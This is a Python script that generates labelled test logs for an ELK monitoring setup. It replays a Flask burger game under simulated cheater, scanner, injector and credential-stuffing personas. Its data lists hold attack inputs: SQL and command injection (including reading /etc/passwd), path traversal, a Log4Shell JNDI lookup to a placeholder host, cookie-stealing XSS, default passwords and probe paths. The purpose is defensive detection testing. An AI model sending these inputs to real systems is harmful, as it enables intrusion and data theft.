"""產生 ELK 測試用的 log：用真的遊戲程式（Flask 測試客戶端）跑各種情境，
來源 IP 換成幾個知名的公開 IP（本機 IP 沒有地理位置，地圖測不出來）。

所有事件都標 labels.env = "test"，在 Kibana 用 `NOT labels.env : "test"` 就能排除。
不會連到任何外部網路，也不會打到正在跑的遊戲伺服器。

用法（在 repo 根目錄，Windows）：
    .\\.venv\\Scripts\\python elk\\tools\\simulate.py
產生的檔案在 elk\\input\\events-test-日期.ndjson，再複製到虛擬機的 elk/input/。
"""
import argparse
import os
import pathlib
import random
import sys
import tempfile

os.environ["APP_ENV"] = "test"   # 一定要在 import config 之前
ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

import config  # noqa: E402
import game  # noqa: E402

# 知名的公開服務 IP（DNS 等基礎設施），只拿來當測試資料的來源位置
PUBLIC_IPS = [
    "8.8.8.8", "1.1.1.1", "9.9.9.9", "168.95.1.1", "101.101.101.101", "114.114.114.114",
    "77.88.8.8", "80.80.80.80", "139.130.4.5", "200.221.11.100", "202.12.27.33", "185.199.108.153",
]
COMMON_LOGINS = [("admin", "admin"), ("admin", "123456"), ("root", "root"), ("admin", "password"),
                 ("test", "test"), ("staff", "staff2024"), ("manager", "qwerty"), ("admin", "admin123")]
SCAN_PATHS = ["/.env", "/wp-login.php", "/admin", "/phpmyadmin/", "/.git/config", "/robots.txt",
              "/staff/login", "/wp-admin/setup-config.php", "/admin/config.php"]
INJECTIONS = [
    ("GET", "/?id=1%27%20OR%20%271%27=%271", None, None),
    ("GET", "/api/leaderboard?sort=score;cat%20/etc/passwd", None, None),
    ("GET", "/static/..%2f..%2fapp.py", None, None),
    ("GET", "/", None, "${jndi:ldap://203.0.113.9/a}"),
]
XSS_NAMES = ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>",
             "'; DROP TABLE games;--", "阿明漢堡店' OR 1=1--"]
NORMAL_NAMES = ["阿明漢堡店", "Bob's Burgers", "深夜食堂", "午餐吃什麼", "快樂廚房"]


class Clock:
    """讓遊戲時間可以快轉，不用真的等煎肉。"""
    def __init__(self):
        self.t = 1_000_000.0

    def __call__(self):
        return self.t

    def wait(self, sec):
        self.t += sec


def client_for(app, ip, ua):
    c = app.test_client()
    c.environ_base.update({"REMOTE_ADDR": ip, "HTTP_USER_AGENT": ua})
    return c


def normal_player(app, clock, ip):
    c = client_for(app, ip, ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
                                   "Chrome/141.0.0.0 Safari/537.36"))
    c.get("/")
    gid = c.post("/api/game/start", json={"level": 1}).json["game_id"]
    started, score = clock.t, 0
    for _ in range(3):
        order = c.post("/api/order/new", json={"game_id": gid}).json
        if "order_id" not in order:
            clock.wait(order["wait"] + 0.1)
            order = c.post("/api/order/new", json={"game_id": gid}).json
        for item in set(order["steps"]) & set(config.COOK):
            batch = c.post("/api/cook/start", json={"game_id": gid, "item": item,
                                                    "zone": config.COOK_ZONE[item]}).json["batch_id"]
            clock.wait(config.COOK[item][0] + 0.5)
            c.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch})
        clock.wait(len(order["steps"]) * 1.5)
        r = c.post("/api/order/submit", json={"game_id": gid, "order_id": order["order_id"],
                                              "steps": order["steps"], "cook_time": 20, "tips": 3}).json
        score = r.get("score", score)
    clock.t = started + config.level(1)["seconds"] + 0.5   # 時間到就結束（跟前端一樣）
    c.post("/api/game/finish", json={"game_id": gid, "score": score})
    c.post("/api/leaderboard", json={"game_id": gid, "shop_name": random.choice(NORMAL_NAMES)})


def cheater(app, clock, ip):
    c = client_for(app, ip, "python-requests/2.32.3")
    gid = c.post("/api/game/start", json={}).json["game_id"]
    order = c.post("/api/order/new", json={"game_id": gid}).json
    batch = c.post("/api/cook/start", json={"game_id": gid, "item": "牛肉"}).json["batch_id"]
    clock.wait(0.5)
    c.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch})                 # undercooked
    body = {"game_id": gid, "order_id": order["order_id"], "steps": order["steps"],
            "cook_time": 0.1, "tips": 999999}
    c.post("/api/order/submit", json=body)                                            # too_fast、abnormal_value
    c.post("/api/order/submit", json=body)                                            # replay
    c.post("/api/order/submit", json={**body, "order_id": "deadbeef"})                # unknown_order
    clock.wait(config.level(1)["seconds"] + 10)
    c.post("/api/order/submit", json=body)                                            # expired_game（結束後還出餐）
    c.post("/api/game/finish", json={"game_id": gid, "score": 99999999})              # score_mismatch
    c.post("/api/leaderboard", json={"game_id": gid, "shop_name": "第一名是我"})


def scanner(app, clock, ip):
    c = client_for(app, ip, random.choice(["Mozilla/5.0 zgrab/0.x", "curl/8.5.0", "Go-http-client/1.1"]))
    for path in random.sample(SCAN_PATHS, 5):
        c.get(path)


def injector(app, clock, ip):
    for method, path, body, ua in INJECTIONS:
        c = client_for(app, ip, ua or "sqlmap/1.8.2#stable (https://sqlmap.org)")
        c.open(path, method=method, json=body)
    c = client_for(app, ip, "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0")
    gid = c.post("/api/game/start", json={}).json["game_id"]
    clock.wait(config.level(1)["seconds"] + 1)
    c.post("/api/game/finish", json={"game_id": gid, "score": 0})
    c.post("/api/leaderboard", json={"game_id": gid, "shop_name": random.choice(XSS_NAMES)})


def credential_stuffer(app, clock, ip):
    c = client_for(app, ip, "Mozilla/5.0 (compatible; Hydra)")
    c.get("/staff/login")
    for user, pw in random.sample(COMMON_LOGINS, 4):
        c.post("/staff/login", data={"username": user, "password": pw})


def browse_only(app, clock, ip):
    c = client_for(app, ip, "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 "
                            "(KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1")
    c.get("/")
    c.get("/api/leaderboard")


def crawler(app, clock, ip):
    c = client_for(app, ip, "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")
    c.get("/robots.txt")
    c.get("/")


def bot_player(app, clock, ip):
    """用程式照規矩玩（沒有作弊），標籤應該是「自動化程式」。"""
    c = client_for(app, ip, "python-requests/2.32.3")
    gid = c.post("/api/game/start", json={"level": 1}).json["game_id"]
    order = c.post("/api/order/new", json={"game_id": gid}).json
    for item in set(order["steps"]) & set(config.COOK):
        batch = c.post("/api/cook/start", json={"game_id": gid, "item": item,
                                                "zone": config.COOK_ZONE[item]}).json["batch_id"]
        clock.wait(config.COOK[item][0] + 0.5)
        c.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch})
    clock.wait(len(order["steps"]) * 1.5)
    c.post("/api/order/submit", json={"game_id": gid, "order_id": order["order_id"],
                                      "steps": order["steps"], "cook_time": 20, "tips": 3})


# 每個 IP 固定一種角色（比較像真實訪客），依序分配給 PUBLIC_IPS
PERSONAS = [normal_player, normal_player, normal_player, browse_only, crawler, bot_player,
            cheater, cheater, scanner, scanner, injector, credential_stuffer]


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--out", default=str(ROOT / "elk" / "input"), help="輸出資料夾")
    parser.add_argument("--rounds", type=int, default=3, help="每個 IP 跑幾輪隨機情境")
    parser.add_argument("--seed", type=int, default=None)
    args = parser.parse_args()
    random.seed(args.seed)

    out = pathlib.Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    tmp = pathlib.Path(tempfile.mkdtemp())
    config.LOG_DIR = tmp
    config.DB_PATH = tmp / "simulate.db"
    clock = Clock()
    game.clock = clock

    from app import create_app
    app = create_app()
    for _ in range(args.rounds):
        for ip, persona in zip(PUBLIC_IPS, PERSONAS):
            persona(app, clock, ip)

    count = 0
    for src in sorted(tmp.glob("events-*.ndjson")):
        dest = out / src.name.replace("events-", "events-test-")
        text = src.read_text(encoding="utf-8")
        count += text.count("\n")
        with open(dest, "a", encoding="utf-8", newline="\n") as f:
            f.write(text)
        print(f"寫入 {dest}")
    print(f"共 {count} 筆測試事件（labels.env = test）")


if __name__ == "__main__":
    main()
